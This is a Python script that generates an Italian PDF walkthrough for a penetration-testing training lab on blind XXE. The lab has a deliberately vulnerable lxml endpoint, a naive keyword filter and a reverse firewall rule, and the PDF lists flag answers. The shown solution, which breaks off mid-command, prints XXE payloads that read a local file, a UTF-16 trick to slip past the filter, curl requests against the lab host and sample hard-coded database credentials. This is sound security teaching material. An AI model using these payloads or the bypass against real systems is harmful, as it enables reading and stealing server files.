# -*- coding: utf-8 -*-
# Genera docs/labs/blind-courier/blind-courier_explanation.pdf.
# Uso (Python di Windows): python tools/build_pdfs.py blind-courier
import os
from reportlab.lib.pagesizes import A4
from reportlab.lib.units import mm
from reportlab.lib import colors
from reportlab.lib.styles import ParagraphStyle
from reportlab.lib.enums import TA_LEFT
from reportlab.platypus import (SimpleDocTemplate, Paragraph, Spacer, Table, TableStyle,
                                 Image, KeepTogether)
from reportlab.pdfbase.pdfmetrics import stringWidth

import os
import sys

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "..", "tools"))
from labdoc import lab_dir, diagram  # noqa: E402

LAB_DIR = lab_dir("blind-courier")
SCREENSHOT = os.path.join(LAB_DIR, "avvia-lab-screenshot.jpg")
DIAGRAM = diagram("blind-courier", "blind-courier-topology")
OUT_PDF = os.path.join(LAB_DIR, "blind-courier_explanation.pdf")

INK = colors.HexColor("#1a2332")
MUTED = colors.HexColor("#5b6685")
ACCENT = colors.HexColor("#c0392b")
LINE = colors.HexColor("#d8dde6")
PANEL = colors.HexColor("#f4f6f9")

styles = {
    "H1c": ParagraphStyle("H1c", fontName="Helvetica-Bold", fontSize=18, leading=22,
                           textColor=INK, spaceAfter=4),
    "Meta": ParagraphStyle("Meta", fontName="Helvetica", fontSize=9.5, leading=13,
                            textColor=MUTED, spaceAfter=2),
    "H2c": ParagraphStyle("H2c", fontName="Helvetica-Bold", fontSize=13.5, leading=17,
                           textColor=ACCENT, spaceBefore=14, spaceAfter=6),
    "H3c": ParagraphStyle("H3c", fontName="Helvetica-Bold", fontSize=10.5, leading=14,
                           textColor=INK, spaceBefore=8, spaceAfter=3),
    "Bodyc": ParagraphStyle("Bodyc", fontName="Helvetica", fontSize=9.7, leading=14,
                             textColor=INK, spaceAfter=6, alignment=TA_LEFT),
    "Bullet": ParagraphStyle("Bullet", fontName="Helvetica", fontSize=9.7, leading=14,
                              textColor=INK, leftIndent=12, bulletIndent=0, spaceAfter=4),
    "Caption": ParagraphStyle("Caption", fontName="Helvetica-Oblique", fontSize=8.5, leading=11,
                               textColor=MUTED, spaceBefore=3, spaceAfter=10),
    "CellHead": ParagraphStyle("CellHead", fontName="Helvetica-Bold", fontSize=9, leading=12,
                                textColor=colors.white),
    "Cell": ParagraphStyle("Cell", fontName="Helvetica", fontSize=8.8, leading=12.5, textColor=INK),
    "CodeBlock": ParagraphStyle("CodeBlock", fontName="Courier", fontSize=8.3, leading=11.5,
                                 textColor=INK, backColor=PANEL, borderPadding=6,
                                 spaceBefore=4, spaceAfter=8),
}


def P(text, style="Bodyc"):
    return Paragraph(text, styles[style])


def bullets(items):
    out = []
    for it in items:
        out.append(Paragraph("&#8226;&nbsp;&nbsp;" + it, styles["Bullet"]))
    return out


def code_block(lines):
    text = "<br/>".join(l.replace(" ", "&nbsp;") for l in lines)
    return Paragraph(text, styles["CodeBlock"])


def fitted_image(path, max_w, max_h):
    from PIL import Image as PILImage
    iw, ih = PILImage.open(path).size
    ratio = min(max_w / iw, max_h / ih)
    return Image(path, width=iw * ratio, height=ih * ratio)


def head_row(cols):
    return [Paragraph(c, styles["CellHead"]) for c in cols]


def body_row(cols):
    return [Paragraph(c, styles["Cell"]) for c in cols]


def make_table(data, col_widths, header_bg=ACCENT):
    t = Table(data, colWidths=col_widths, repeatRows=1)
    t.setStyle(TableStyle([
        ("BACKGROUND", (0, 0), (-1, 0), header_bg),
        ("GRID", (0, 0), (-1, -1), 0.6, LINE),
        ("VALIGN", (0, 0), (-1, -1), "TOP"),
        ("LEFTPADDING", (0, 0), (-1, -1), 6),
        ("RIGHTPADDING", (0, 0), (-1, -1), 6),
        ("TOPPADDING", (0, 0), (-1, -1), 5),
        ("BOTTOMPADDING", (0, 0), (-1, -1), 5),
        ("ROWBACKGROUNDS", (0, 1), (-1, -1), [colors.white, PANEL]),
    ]))
    return t


story = []

story.append(P("Il corriere cieco &mdash; Explanation", "H1c"))
story.append(P("Ruolo: Penetration Tester &mdash; tier va (Vulnerability Analyst, CREST CPSA)", "Meta"))
story.append(P("Lab id: blind-courier &middot; Difficolt&agrave;: Avanzato &middot; Durata stimata: ~2h-2.5h", "Meta"))
story.append(P("Lab component: lxr:net-perimeter (condiviso con &ldquo;Primo contatto&rdquo;, &ldquo;Come da "
               "manuale&rdquo;, &ldquo;Il linguaggio del rischio&rdquo;, &ldquo;La cassetta degli attrezzi&rdquo;, "
               "&ldquo;La copia di troppo&rdquo;, &ldquo;Oltre la cartella&rdquo;, &ldquo;Per procura&rdquo; e "
               "&ldquo;Il messaggio nascosto&rdquo;)", "Meta"))

story.append(P("1. Schermata del lab (Avvia lab)", "H2c"))
story.append(P("Screenshot reale della pagina di briefing cos&igrave; come appare oggi in piattaforma (versione "
               "HTB-restyled). La pagina &egrave; un mock-up concettuale: non c&#39;&egrave; un ambiente live dietro. "
               "Come per i lab precedenti, nessun dato tecnico &egrave; gi&agrave; pronto da leggere nel testo: ogni "
               "finding deve emergere da un&#39;azione eseguita davvero (vedi sezione 7).", "Bodyc"))
story.append(fitted_image(SCREENSHOT, 160 * mm, 95 * mm))
story.append(Spacer(1, 10))

story.append(P("2. Infrastruttura", "H2c"))
story.append(P("Questo lab riusa interamente l&#39;ambiente di &ldquo;Primo contatto&rdquo; (stesso lxr:net-perimeter), "
               "con l&#39;infrastruttura ereditata com&#39;era alla fine di &ldquo;Il messaggio nascosto&rdquo;: "
               "Nginx resta davanti ad Apache su meridian-web01, reverse proxy pubblico sulla porta 80 che inoltra "
               "tutto il traffico ad Apache su 127.0.0.1:8080 &mdash; nessuna delle due configurazioni cambia qui. "
               "Configure_Apache, gi&agrave; esteso pi&ugrave; volte nei lab precedenti, viene esteso ancora per "
               "pubblicare la pagina /partner/ con il modulo &ldquo;Controllo disponibilit&agrave;&rdquo; e "
               "l&#39;endpoint che lo riceve, /cgi-bin/partner-stock-check.py &mdash; ma stavolta senza "
               "pubblicizzarli: nessun link nel menu del sito, nessun riferimento in home page. L&#39;unica traccia "
               "pubblica &egrave; in robots.txt, che ora elenca anche /cgi-bin/ e /partner/ come Disallow, oltre a "
               "/legacy-build/, gi&agrave; noto da &ldquo;La copia di troppo&rdquo;; lo stesso path /partner/ si "
               "trova comunque con un content discovery su wordlist comune, dato che &ldquo;partner&rdquo; &egrave; "
               "una parola generica &mdash; /legacy-build/ invece non compare nelle wordlist comuni e si scopre "
               "solo da robots.txt. La pagina di /partner/ descrive il servizio ma non rivela mai il percorso del "
               "file bersaglio: quel dettaglio resta nel vecchio file di backup "
               "/legacy-build/catalog-connector.php.bak, lo stesso gi&agrave; pubblicato da &ldquo;La copia di "
               "troppo&rdquo; &mdash; qui il file contiene anche una riga dimenticata che legge "
               "/etc/meridian/node-id, il file che identifica il nodo del cluster che risponde (vedi sezione 7). "
               "Prima di passare il documento al parser, lo script applica per&ograve; un controllo ingenuo: "
               "scandisce i byte grezzi del corpo in "
               "cerca delle stringhe DOCTYPE ed ENTITY e, se le trova, rifiuta la richiesta senza nemmeno interpellare "
               "il parser (vedi sezione 7) &mdash; un ostacolo in pi&ugrave; rispetto alla sola lettura/elaborazione "
               "dell&#39;XML. Superato quel controllo, lo script elabora il documento con la libreria XML lxml, "
               "molto diffusa, con il caricamento di DTD ed entit&agrave; esterne lasciato attivo, ed estrae solo il "
               "risultato booleano da restituire &mdash; nessun altro dato del documento torna mai nella risposta. A "
               "differenza degli altri lab, qui serve un componente davvero nuovo: la libreria standard di Python "
               "(xml.etree.ElementTree, xml.dom.minidom, xml.sax) non &egrave; in grado di eseguire "
               "l&#39;interpolazione di entit&agrave; richiesta da questa tecnica (vedi sezione 3), quindi "
               "l&#39;endpoint si appoggia a python3-lxml, il collegamento Python a libxml2 &mdash; da qui "
               "Install_Python_Lxml, l&#39;unico Install_* nuovo di questo lab. Nessuna nuova VM, ma una "
               "modifica di rete c&#39;&egrave;, ed &egrave; l&#39;unica, oltre a essere un prerequisito "
               "dell&#39;intera infrastruttura, non un dettaglio: il firewall di VyOS, che in tutti i lab "
               "precedenti lasciava passare solo attaccante &rarr; Meridian (198.51.100.0/24&gt;203.0.113.0/28) e "
               "l&#39;uscita dell&#39;attaccante verso internet (198.51.100.0/24&gt;0.0.0.0/0, con il NAT da "
               "eth0), default drop, qui consente anche la direzione opposta (203.0.113.0/28&gt;198.51.100.0/24). "
               "Senza quella regola il server non potrebbe mai contattare il listener dell&#39;attaccante e la "
               "tecnica out-of-band non funzionerebbe affatto.", "Bodyc"))
story.append(fitted_image(DIAGRAM, 160 * mm, 100 * mm))
story.append(Spacer(1, 10))

story.append(P("3. Perch&eacute; queste scelte", "H2c"))
story.append(P("Storytelling", "H3c"))
story.extend(bullets([
    "<b>Episodio a s&eacute;</b>: lo scenario &egrave; una verifica indipendente prima di attivare in produzione un "
    "nuovo endpoint B2B per un grossista storico &mdash; nessun riferimento ai lab precedenti, nessun collegamento "
    "alla loro trama. Solo l&#39;infrastruttura di rete &egrave; condivisa (sezione 2).",
    "<b>Salto di difficolt&agrave; deliberato</b>: a differenza di ogni lab precedente, qui la risposta "
    "dell&#39;applicazione non mostra mai il dato rubato (&egrave; &ldquo;blind&rdquo;) &mdash; bisogna far s&igrave; "
    "che sia il server stesso, di nascosto, a spedire il dato rubato altrove, su un canale completamente separato "
    "dalla richiesta originale.",
    "<b>Tre ostacoli in sequenza, non uno solo</b>: per la prima volta in questo tier la catena ha tre livelli "
    "distinti da superare, non uno &mdash; trovare un endpoint che non &egrave; linkato da nessuna parte, dedurre da "
    "s&eacute; il formato della richiesta che si aspetta, e aggirare un filtro applicativo prima ancora di arrivare "
    "al parser XML. Ognuno dei tre, da solo, sarebbe gi&agrave; stato il livello di difficolt&agrave; di un lab "
    "precedente.",
    "<b>Pura identificazione, zero exploitation</b>: l&#39;obiettivo &egrave; dimostrare che l&#39;esfiltrazione "
    "funziona end-to-end (un file arriva davvero sul server dell&#39;attaccante), non concatenare ulteriori attacchi "
    "&mdash; coerente col tier va.",
]))
story.append(P("Infrastrutturali", "H3c"))
story.extend(bullets([
    "Configure_Apache, gi&agrave; esteso pi&ugrave; volte, viene esteso ancora &mdash; nessuna nuova VM; Nginx e il "
    "suo inoltro verso 127.0.0.1:8080 restano esattamente come configurati in &ldquo;Il messaggio nascosto&rdquo;. "
    "Una modifica di rete c&#39;&egrave; per&ograve;, ed &egrave; l&#39;unica (vedi sezione 2): &egrave; un "
    "prerequisito dell&#39;infrastruttura, non un dettaglio, perch&eacute; senza di essa l&#39;intero lab sarebbe "
    "incompletabile.",
    "<b>Configure_VyOS_Firewall</b>, l&#39;unica modifica di rete di questo lab: il firewall che in ogni altro lab "
    "della serie lascia passare solo attaccante &rarr; Meridian (pi&ugrave; l&#39;uscita dell&#39;attaccante verso "
    "internet) qui consente anche la direzione opposta, perch&eacute; "
    "tutta la tecnica si regge sul fatto che sia il server a chiamare il listener dell&#39;attaccante, non "
    "viceversa. Il componente filtra solo per rete, non per porta, quindi la direzione si apre per intero &mdash; "
    "va bene, &egrave; esattamente la premessa del lab: un server che pu&ograve; uscire.",
    "Un componente davvero nuovo, per la prima volta in questo tier: Install_Python_Lxml. Il motivo non &egrave; "
    "stilistico ma tecnico &mdash; i moduli XML gi&agrave; inclusi in Python 3 non sono in grado di eseguire "
    "l&#39;interpolazione di un&#39;entit&agrave; parametro esterna dentro il valore di un&#39;altra entit&agrave;, il "
    "passaggio su cui si regge l&#39;intera tecnica (vedi sezione 7): senza lxml l&#39;esfiltrazione non parte, "
    "oppure parte con un valore vuoto.",
    "Il filtro byte-level davanti al parser (sezione 2) &egrave; comportamento di Configure_Apache, non un "
    "componente a s&eacute;: nessun nuovo Install_*, solo logica aggiunta allo stesso script gi&agrave; pubblicato.",
]))
story.append(P("Sul tool", "H3c"))
story.extend(bullets([
    "Nessun nuovo tool per l&#39;attaccante: Burp Suite Community, gi&agrave; incluso in questa Kali, basta per "
    "intercettare e modificare la richiesta (Proxy, Repeater) e per ricodificarla in UTF-16 (tab Hex).",
    "A differenza del lab ufficiale di PortSwigger su questa stessa tecnica, qui non serve Burp Suite "
    "<i>Professional</i> n&eacute; il suo servizio Collaborator: quell&#39;ambiente richiede un servizio OOB ospitato "
    "perch&eacute; lo studente non ha un proprio server raggiungibile da internet. Qui invece l&#39;attaccante ha "
    "gi&agrave; il proprio Kali raggiunto dalla rete Meridian nella topologia &mdash; vero perch&eacute; il "
    "firewall lo consente esplicitamente (vedi sezione 2): &egrave; la differenza concreta rispetto "
    "all&#39;ambiente di PortSwigger, dove serve Collaborator proprio perch&eacute; quel raggiungimento non "
    "c&#39;&egrave;. Un semplice <font face=\"Courier\">"
    "python3 -m http.server</font> sulla porta 8000 ospita il DTD malevolo e riceve l&#39;esfiltrazione, "
    "sostituendo del tutto Collaborator.",
]))

story.append(P("4. Obiettivi", "H2c"))
flag_rows = [
    head_row(["#", "Domanda", "Risposta"]),
    body_row(["1",
              "Qual &egrave; il percorso assoluto del file che il server legge durante l&#39;attacco?",
              "FLAG{/etc/meridian/node-id}"]),
    body_row(["2",
              "Nel log del tuo listener, quale indirizzo IP ha scaricato il DTD?",
              "FLAG{203.0.113.10}"]),
    body_row(["3", "Qual &egrave; il contenuto del file esfiltrato?",
              "FLAG{meridian-web01}"]),
]
story.append(make_table(flag_rows, [14 * mm, 108 * mm, 48 * mm]))
story.append(Spacer(1, 8))
story.append(P("Ogni flag ha un&#39;unica risposta possibile, indipendente dalle scelte libere dello studente "
               "(nome dell&#39;entit&agrave;, nome del file .dtd, porta del listener, nome del parametro): la 1 "
               "&egrave; scritta nel vecchio file di backup lasciato in /legacy-build/, la 2 e la 3 sono valori "
               "fissi che compaiono nel log del listener a prescindere da come lo studente ha costruito il "
               "payload.", "Bodyc"))
story.append(P("Mappatura ECSF: Task T1 &ldquo;Identify, analyse and assess technical and organisational "
               "cybersecurity vulnerabilities&rdquo; + T8 &ldquo;Deploy penetration testing tools and test "
               "programs&rdquo; &middot; Skill S8 &ldquo;Use penetration testing tools effectively&rdquo; + S9 "
               "&ldquo;Conduct technical analysis and reporting&rdquo; + S10 &ldquo;Decompose and analyse systems to "
               "identify weaknesses and ineffective controls&rdquo; &middot; Knowledge K5 &ldquo;Computer networks "
               "security&rdquo; + K10 &ldquo;Computer systems vulnerabilities&rdquo;.", "Bodyc"))
story.append(P("Perch&eacute; questi obiettivi", "H3c"))
story.extend(bullets([
    "<b>Flag 1 (il file preso di mira)</b>: trovare, in un vecchio file di backup dimenticato e non nella pagina "
    "dell&#39;endpoint stesso, qual &egrave; il dato che il payload deve raggiungere &mdash; un prerequisito da "
    "scovare prima ancora di costruire il DTD, non un tentativo alla cieca su un file qualunque &mdash; T1/K10.",
    "<b>Flag 2 (chi ha davvero contattato il listener)</b>: confermare che a muoversi &egrave; stato il server "
    "Meridian (203.0.113.10), non il proprio browser &mdash; la prova che la richiesta &egrave; stata fatta "
    "eseguire al bersaglio, non solo osservata &mdash; S9/S10.",
    "<b>Flag 3 (il dato esfiltrato)</b>: verificare che il contenuto del file &egrave; arrivato intatto fino al "
    "proprio canale di ascolto dopo aver superato il filtro &mdash; la conferma finale che l&#39;intera catena, "
    "incluso il bypass UTF-16, ha funzionato end-to-end &mdash; S8/S9.",
]))

story.append(P("5. Tool, OS e configurazioni", "H2c"))
tool_rows = [
    head_row(["Host", "OS", "Install", "Configure"]),
    body_row(["meridian-web01", "Ubuntu Server 22.04 LTS",
               "Install_Python_Lxml: pacchetto python3-lxml (4.8.0, quella dei repository di Ubuntu 22.04), "
               "bloccato con apt-mark hold",
               "Configure_Apache (esteso ancora: pubblica /cgi-bin/partner-stock-check.py e la pagina /partner/ "
               "dietro Nginx, senza linkarli da nessuna parte &mdash; solo in robots.txt; il percorso del file "
               "bersaglio non &egrave; sulla pagina, ma nel vecchio .bak gi&agrave; pubblicato in /legacy-build/ da "
               "&ldquo;La copia di troppo&rdquo;; un filtro scandisce i byte del corpo in cerca di DOCTYPE/ENTITY "
               "prima di passare il documento a lxml, che elabora con il caricamento di entit&agrave; e DTD esterni "
               "lasciato attivo)"]),
    body_row(["attacker", "Kali Linux 2026.x", "- (Burp Suite Community gi&agrave; in Kali)",
               "- (python3 -m http.server usato come listener OOB, nessuna configurazione permanente)"]),
    body_row(["router", "VyOS 1.5", "- (OS gi&agrave; completo)",
               "Configure_VyOS_Firewall (consente il traffico in entrambe le direzioni fra la rete "
               "dell&#39;analista e il blocco Meridian, perch&eacute; l&#39;esfiltrazione out-of-band parte dal "
               "server verso il listener dell&#39;attaccante; verso internet esce solo l&#39;analista, con il NAT "
               "da eth0 come in Primo contatto; tutto il resto resta drop)"]),
]
story.append(make_table(tool_rows, [28 * mm, 32 * mm, 38 * mm, 72 * mm]))
story.append(Spacer(1, 8))
story.extend(bullets([
    "Install_Python_Lxml &egrave; l&#39;unico Install_* nuovo di questo lab: la libreria standard di Python non "
    "basta (vedi sezione 3), quindi non &egrave; il solito caso in cui &ldquo;il necessario &egrave; gi&agrave; sul "
    "sistema&rdquo;.",
    "Configure_Apache resta solo Configure: pubblica un nuovo script e una nuova pagina, non installa pacchetti.",
    "Nessuna modifica ai servizi esistenti oltre a questo: Nginx e il bind di Apache restano configurati esattamente "
    "come in &ldquo;Il messaggio nascosto&rdquo;, OpenSSH e MySQL come nei lab precedenti.",
]))

story.append(P("6. Playbook section", "H2c"))
pb_rows = [
    head_row(["Host", "Ruolo", "Tipo", "Descrizione"]),
    body_row(["meridian-web01", "Install_Python_Lxml", "Install",
               "Installa python3-lxml (4.8.0, dai repository di Ubuntu 22.04) e lo blocca con apt-mark hold: "
               "collega Python a libxml2, l&#39;unica libreria disponibile in grado di interpolare un&#39;entit&agrave; "
               "parametro esterna dentro il valore di un&#39;altra entit&agrave; &mdash; la libreria standard di "
               "Python non lo fa."]),
    body_row(["meridian-web01", "Configure_Apache", "Configure",
               "Pubblica la pagina /partner/ con il modulo &ldquo;Controllo disponibilit&agrave;&rdquo; e "
               "l&#39;endpoint /cgi-bin/partner-stock-check.py che lo riceve, raggiungibile dall&#39;esterno tramite "
               "Nginx ma non linkato dal menu del sito: compare solo come Disallow in robots.txt. La pagina non "
               "rivela il percorso del file bersaglio n&eacute; il formato della richiesta: il percorso "
               "/etc/meridian/node-id emerge solo dal vecchio file di backup /legacy-build/catalog-connector.php.bak, "
               "gi&agrave; pubblicato da &ldquo;La copia di troppo&rdquo;. Prima di elaborare il documento, lo "
               "script scandisce i byte grezzi del corpo in cerca delle stringhe DOCTYPE/ENTITY e rifiuta la "
               "richiesta se le trova; superato il filtro, elabora l&#39;XML con lxml senza disabilitare il "
               "caricamento di entit&agrave; esterne o DTD esterni, e restituisce solo un esito booleano &mdash; "
               "nessun altro dato del documento elaborato torna mai nella risposta."]),
    body_row(["router", "Configure_VyOS_Firewall", "Configure",
               "Consente il traffico in entrambe le direzioni fra la rete dell&#39;analista e il blocco "
               "Meridian, perch&eacute; l&#39;esfiltrazione out-of-band parte dal server verso il listener "
               "dell&#39;attaccante; come in tutti i lab, l&#39;analista esce anche verso internet (NAT da eth0); "
               "tutto il resto resta drop. Il componente filtra solo per rete, non per "
               "porta, quindi la direzione si apre per intero."]),
]
story.append(make_table(pb_rows, [26 * mm, 36 * mm, 20 * mm, 88 * mm]))

story.append(P("7. Lab solution", "H2c"))
story.append(P("1. Preparare il listener e avviare Burp", "H3c"))
story.append(P("Sul proprio Kali si crea una cartella vuota e, al suo interno, si avvia un piccolo server HTTP che "
               "far&agrave; da listener per l&#39;esfiltrazione:", "Bodyc"))
story.append(code_block(["mkdir ~/oob && cd ~/oob", "python3 -m http.server 8000"]))
story.append(P("Questo stesso server former&agrave; anche il DTD malevolo: baster&agrave; salvare i file nella "
               "stessa cartella, e qualunque richiesta in arrivo comparir&agrave; subito nel suo log. Si avvia poi "
               "Burp Suite Community (gi&agrave; installata su questa Kali) e si passa il browser dal suo proxy "
               "interno su 127.0.0.1:8080, come nei lab precedenti.", "Bodyc"))

story.append(P("2. Cosa esiste che non &egrave; nel menu", "H3c"))
story.append(P("Il sito &egrave; la vetrina di un negozio di abbigliamento outdoor: il menu ha solo Home, Prodotti, "
               "Contatti, nessun link verso aree tecniche. Si parte da /robots.txt, una richiesta che non richiede "
               "nessun tool n&eacute; nessun indizio precedente:", "Bodyc"))
story.append(code_block([
    "User-agent: *",
    "Disallow: /cgi-bin/",
    "Disallow: /legacy-build/",
    "Disallow: /partner/",
]))
story.append(P("Robots.txt &egrave; l&#39;elenco di ci&ograve; che il sito non vuole far indicizzare: per chi testa "
               "&egrave; quindi l&#39;elenco di ci&ograve; che esiste e non &egrave; linkato. Tre indizi: /cgi-bin/ "
               "(c&#39;&egrave; codice che viene eseguito), /legacy-build/ (roba vecchia lasciata l&igrave;, gi&agrave; "
               "nota da &ldquo;La copia di troppo&rdquo;), /partner/ (area fornitori). Alternativa parziale: un "
               "content discovery con gobuster/dirb/ffuf trova /partner/, perch&eacute; &ldquo;partner&rdquo; "
               "&egrave; una voce di qualunque wordlist comune; non trova invece /legacy-build/, che non compare "
               "in common.txt &mdash; quella cartella si scopre solo da robots.txt.",
               "Bodyc"))
story.append(code_block(["gobuster dir -u http://203.0.113.10 -w /usr/share/wordlists/dirb/common.txt"]))

story.append(P("3. L&#39;area partner", "H3c"))
story.append(P("Si apre http://203.0.113.10/partner/. La pagina contiene il titolo &ldquo;Integrazione "
               "partner&rdquo;, il testo &ldquo;Area riservata ai grossisti con contratto di fornitura. Il servizio "
               "di controllo disponibilit&agrave; riceve un documento XML e risponde con l&#39;esito della "
               "richiesta.&rdquo;, un modulo &ldquo;Controllo disponibilit&agrave;&rdquo; con un campo &ldquo;Codice "
               "prodotto&rdquo; precompilato a 1001, e la frase &ldquo;Ogni richiesta viene elaborata da uno dei "
               "nodi del cluster: il nome del nodo che risponde finisce nel log del server, non nella "
               "risposta.&rdquo;", "Bodyc"))
story.append(P("Due informazioni da notare: il servizio riceve XML scritto dal client &mdash; se legge XML, forse "
               "legge anche le entit&agrave;; ed esiste un dato che il server conosce (il nome del nodo) e che non "
               "restituisce mai, il seme dell&#39;idea di un canale fuori banda, ed &egrave; l&#39;unico aiuto che "
               "la pagina d&agrave;. La pagina NON dice il formato della richiesta e NON nomina nessun file.",
               "Bodyc"))

story.append(P("4. Il file dimenticato &mdash; Flag 1", "H3c"))
story.append(P("http://203.0.113.10/legacy-build/ risponde 403 Forbidden: la cartella esiste ma l&#39;elenco dei "
               "file non viene mostrato, serve il nome di un file. Nel sorgente della home page (Ctrl+U, o la "
               "Response in Raw su Burp &mdash; lo stesso punto gi&agrave; trovato in &ldquo;La copia di "
               "troppo&rdquo;) c&#39;&egrave; un commento HTML lasciato da uno sviluppatore:", "Bodyc"))
story.append(code_block(["&lt;!-- TODO: rimuovere catalog-connector.php dopo il refactor --&gt;"]))
story.append(P("Il file originale non c&#39;&egrave; pi&ugrave;, ma la copia di sicurezza fatta al volo "
               "s&igrave;: http://203.0.113.10/legacy-build/catalog-connector.php.bak", "Bodyc"))
story.append(code_block([
    "&lt;?php",
    "// Connettore catalogo prodotti - versione precedente al refactor",
    "$db_host = &#39;localhost&#39;;",
    "$db_user = &#39;catalog_ro&#39;;",
    "$db_pass = &#39;Catal0g_RO_2024!&#39;;",
    "$db_name = &#39;meridian_catalog&#39;;",
    "$conn = mysqli_connect($db_host, $db_user, $db_pass, $db_name);",
    "if (!$conn) {",
    "&nbsp;&nbsp;&nbsp;&nbsp;die(&#39;Catalogo non disponibile&#39;);",
    "}",
    "// ogni nodo del cluster scrive il suo nome nel log, cos&igrave; l&#39;assistenza sa chi ha risposto",
    "$nodo = trim(file_get_contents(&#39;/etc/meridian/node-id&#39;));",
    "error_log(&#39;catalog-connector nodo=&#39; . $nodo);",
    "?&gt;",
]))
story.append(P("Da qui escono due cose: le credenziali del database (gi&agrave; il soggetto delle flag di &ldquo;La "
               "copia di troppo&rdquo;, non servono qui) e soprattutto il percorso /etc/meridian/node-id, che "
               "&egrave; la FLAG 1 &rarr; FLAG{/etc/meridian/node-id}. Il commento spiega anche cosa contiene quel "
               "file.", "Bodyc"))

story.append(P("5. Farsi dire dal sito come si parla con l&#39;endpoint", "H3c"))
story.append(P("Il formato della richiesta non &egrave; scritto da nessuna parte: si ricava intercettando il "
               "modulo. In Burp: Proxy &rarr; HTTP history &rarr; Clear history; nel browser di Burp si apre "
               "/partner/, si lascia 1001 e si preme &ldquo;Controlla&rdquo;; in HTTP history compare una POST "
               "verso /cgi-bin/partner-stock-check.py; tasto destro &rarr; Send to Repeater (Ctrl+R):", "Bodyc"))
story.append(code_block([
    "POST /cgi-bin/partner-stock-check.py HTTP/1.1",
    "Host: 203.0.113.10",
    "Content-Type: application/xml",
    "Content-Length: 91",
    "",
    "&lt;?xml version=&quot;1.0&quot; encoding=&quot;UTF-8&quot;?&gt;",
    "&lt;stockCheck&gt;&lt;productId&gt;1001&lt;/productId&gt;&lt;/stockCheck&gt;",
]))
story.append(code_block([
    "HTTP/1.1 200 OK",
    "Content-Type: application/xml; charset=utf-8",
    "Server: Apache/2.4.18 (Ubuntu)",
    "",
    "&lt;stockResponse&gt;&lt;availability&gt;disponibile&lt;/availability&gt;&lt;/stockResponse&gt;",
]))
story.append(P("Il modulo usa una fetch() e non un invio normale perch&eacute; un form HTML non pu&ograve; spedire "
               "un corpo application/xml.", "Bodyc"))

story.append(P("6. Primo tentativo: XXE classico, in chiaro", "H3c"))
story.append(P("Nel Repeater si sostituisce SOLO il corpo:", "Bodyc"))
story.append(code_block([
    "&lt;?xml version=&quot;1.0&quot; encoding=&quot;UTF-8&quot;?&gt;",
    "&lt;!DOCTYPE stockCheck [&lt;!ENTITY xxe SYSTEM &quot;file:///etc/meridian/node-id&quot;&gt;]&gt;",
    "&lt;stockCheck&gt;&lt;productId&gt;&amp;xxe;&lt;/productId&gt;&lt;/stockCheck&gt;",
]))
story.append(code_block([
    "HTTP/1.1 400 Bad Request",
    "&lt;stockResponse&gt;&lt;error&gt;schema non ammesso&lt;/error&gt;&lt;/stockResponse&gt;",
]))
story.append(P("C&#39;&egrave; un filtro davanti al parser. Nota di troubleshooting: davanti ad Apache c&#39;&egrave; "
               "Nginx &mdash; se si incolla il payload sopra tutta la richiesta, cancellando la riga POST e gli "
               "header, si riceve un 400 di Nginx e non dell&#39;applicazione. Dal Repeater va sostituito solo il "
               "corpo.", "Bodyc"))

story.append(P("7. Capire com&#39;&egrave; fatto il filtro prima di aggirarlo", "H3c"))
story.append(P("Si manda un documento perfettamente normale, senza nessun DTD, che contiene la parola DOCTYPE come "
               "se fosse un valore:", "Bodyc"))
story.append(code_block([
    "&lt;?xml version=&quot;1.0&quot; encoding=&quot;UTF-8&quot;?&gt;",
    "&lt;stockCheck&gt;&lt;productId&gt;DOCTYPE&lt;/productId&gt;&lt;/stockCheck&gt;",
]))
story.append(code_block([
    "HTTP/1.1 400 Bad Request",
    "&lt;stockResponse&gt;&lt;error&gt;schema non ammesso&lt;/error&gt;&lt;/stockResponse&gt;",
]))
story.append(P("Questo &egrave; il passo che d&agrave; la chiave: il filtro NON legge l&#39;XML, cerca delle parole "
               "nei byte della richiesta prima che il parser entri in gioco. Non distingue una dichiarazione da "
               "una parola scritta in un campo.", "Bodyc"))

story.append(P("8. Il bypass: UTF-16", "H3c"))
story.append(P("Il parser, a differenza del filtro, non decide la codifica dal Content-Type n&eacute; dalla "
               "dichiarazione <font face=\"Courier\">encoding=</font> in cima al documento: la riconosce dal BOM "
               "(byte order mark), i due byte iniziali &mdash; FF FE per UTF-16 little-endian &mdash; che precedono "
               "il testo vero e proprio. Ricodificando l&#39;intero corpo in UTF-16, ogni carattere ASCII diventa "
               "due byte (il carattere seguito da uno 0x00): la parola DOCTYPE, che nei byte grezzi di un documento "
               "UTF-8 &egrave; la sequenza contigua 44 4F 43 54 59 50 45, in UTF-16 diventa 44 00 4F 00 43 00 54 00 "
               "59 00 50 00 45 00 &mdash; la stessa sequenza di byte contigui non esiste pi&ugrave;, il filtro non "
               "trova nulla, ma libxml2 legge il BOM, decodifica correttamente i caratteri, e processa il DOCTYPE "
               "come se nulla fosse. Non serve nemmeno aggiornare la dichiarazione <font face=\"Courier\">"
               "encoding=&quot;UTF-8&quot;</font>: conta il BOM, non quello che c&#39;&egrave; scritto nella prima "
               "riga.", "Bodyc"))
story.append(P("Dalla Kali (Burp Repeater non permette di scrivere comodamente byte UTF-16; per restare in Burp si "
               "usa tasto destro &rarr; Paste from file sul corpo della richiesta):", "Bodyc"))
story.append(code_block([
    "cat &gt; /root/payload.xml &lt;&lt;&#39;FINE&#39;",
    "&lt;?xml version=&quot;1.0&quot; encoding=&quot;UTF-8&quot;?&gt;",
    "&lt;!DOCTYPE stockCheck [&lt;!ENTITY xxe SYSTEM &quot;file:///etc/meridian/node-id&quot;&gt;]&gt;",
    "&lt;stockCheck&gt;&lt;productId&gt;&amp;xxe;&lt;/productId&gt;&lt;/stockCheck&gt;",
    "FINE",
    "",
    "# in UTF-8 viene respinto, come in Burp",
    "curl -s -X POST http://203.0.113.10/cgi-bin/partner-stock-check.py \\",
    "&nbsp;&nbsp;&nbsp;&nbsp;-H &#39;Content-Type: application/xml&#39; --data-binary @/root/payload.xml; echo",
    "&lt;stockResponse&gt;&lt;error&gt;schema non ammesso&lt;/error&gt;&lt;/stockResponse&gt;",
    "",
    "# lo stesso documento in UTF-16",
    "python3 -c &quot;open(&#39;/root/payload16.xml&#39;,&#39;wb&#39;).write(open(&#39;/root/payload.xml&#39;)"
    ".read().encode(&#39;utf-16&#39;))&quot;",
    "curl -s -X POST http://203.0.113.10/cgi-bin/partner-stock-check.py \\",
